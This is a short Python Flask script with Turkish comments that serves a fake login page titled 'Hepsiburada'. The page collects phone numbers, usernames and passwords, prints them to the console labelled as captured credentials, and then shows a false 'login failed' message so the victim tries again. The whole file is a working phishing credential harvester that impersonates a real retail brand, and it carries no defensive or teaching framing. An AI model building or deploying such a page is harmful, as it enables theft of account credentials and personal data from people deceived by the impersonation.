from flask import Flask, render_template_string, request

app = Flask(__name__)

# Basit HTML formu
login_page = """
<!DOCTYPE html>
<html>
<head>
    <title>Hepsiburada</title>
</head>
<body>
    <h2>Giriş Yap</h2>
    <form method="POST">
        Telefon Numarası: <input type="number" name="phonenumber"><br><br>
        Kullanıcı Adı: <input type="text" name="username"><br><br>
        Şifre: <input type="password" name="password"><br><br>
        <input type="submit" value="Giriş Yap">
    </form>
</body>
</html>
"""

# Giriş sayfası
@app.route('/', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']
        phonenumber = request.form['phonenumber']
        print(f"[!] Yakalanan bilgiler -> Telefon Numarası: {phonenumber} | Kullanıcı Adı: {username} | Şifre: {password}")
        return "<h3>Giriş başarısız! Lütfen tekrar deneyin.</h3>"
    return render_template_string(login_page)

if __name__ == '__main__':
    app.run(debug=True)
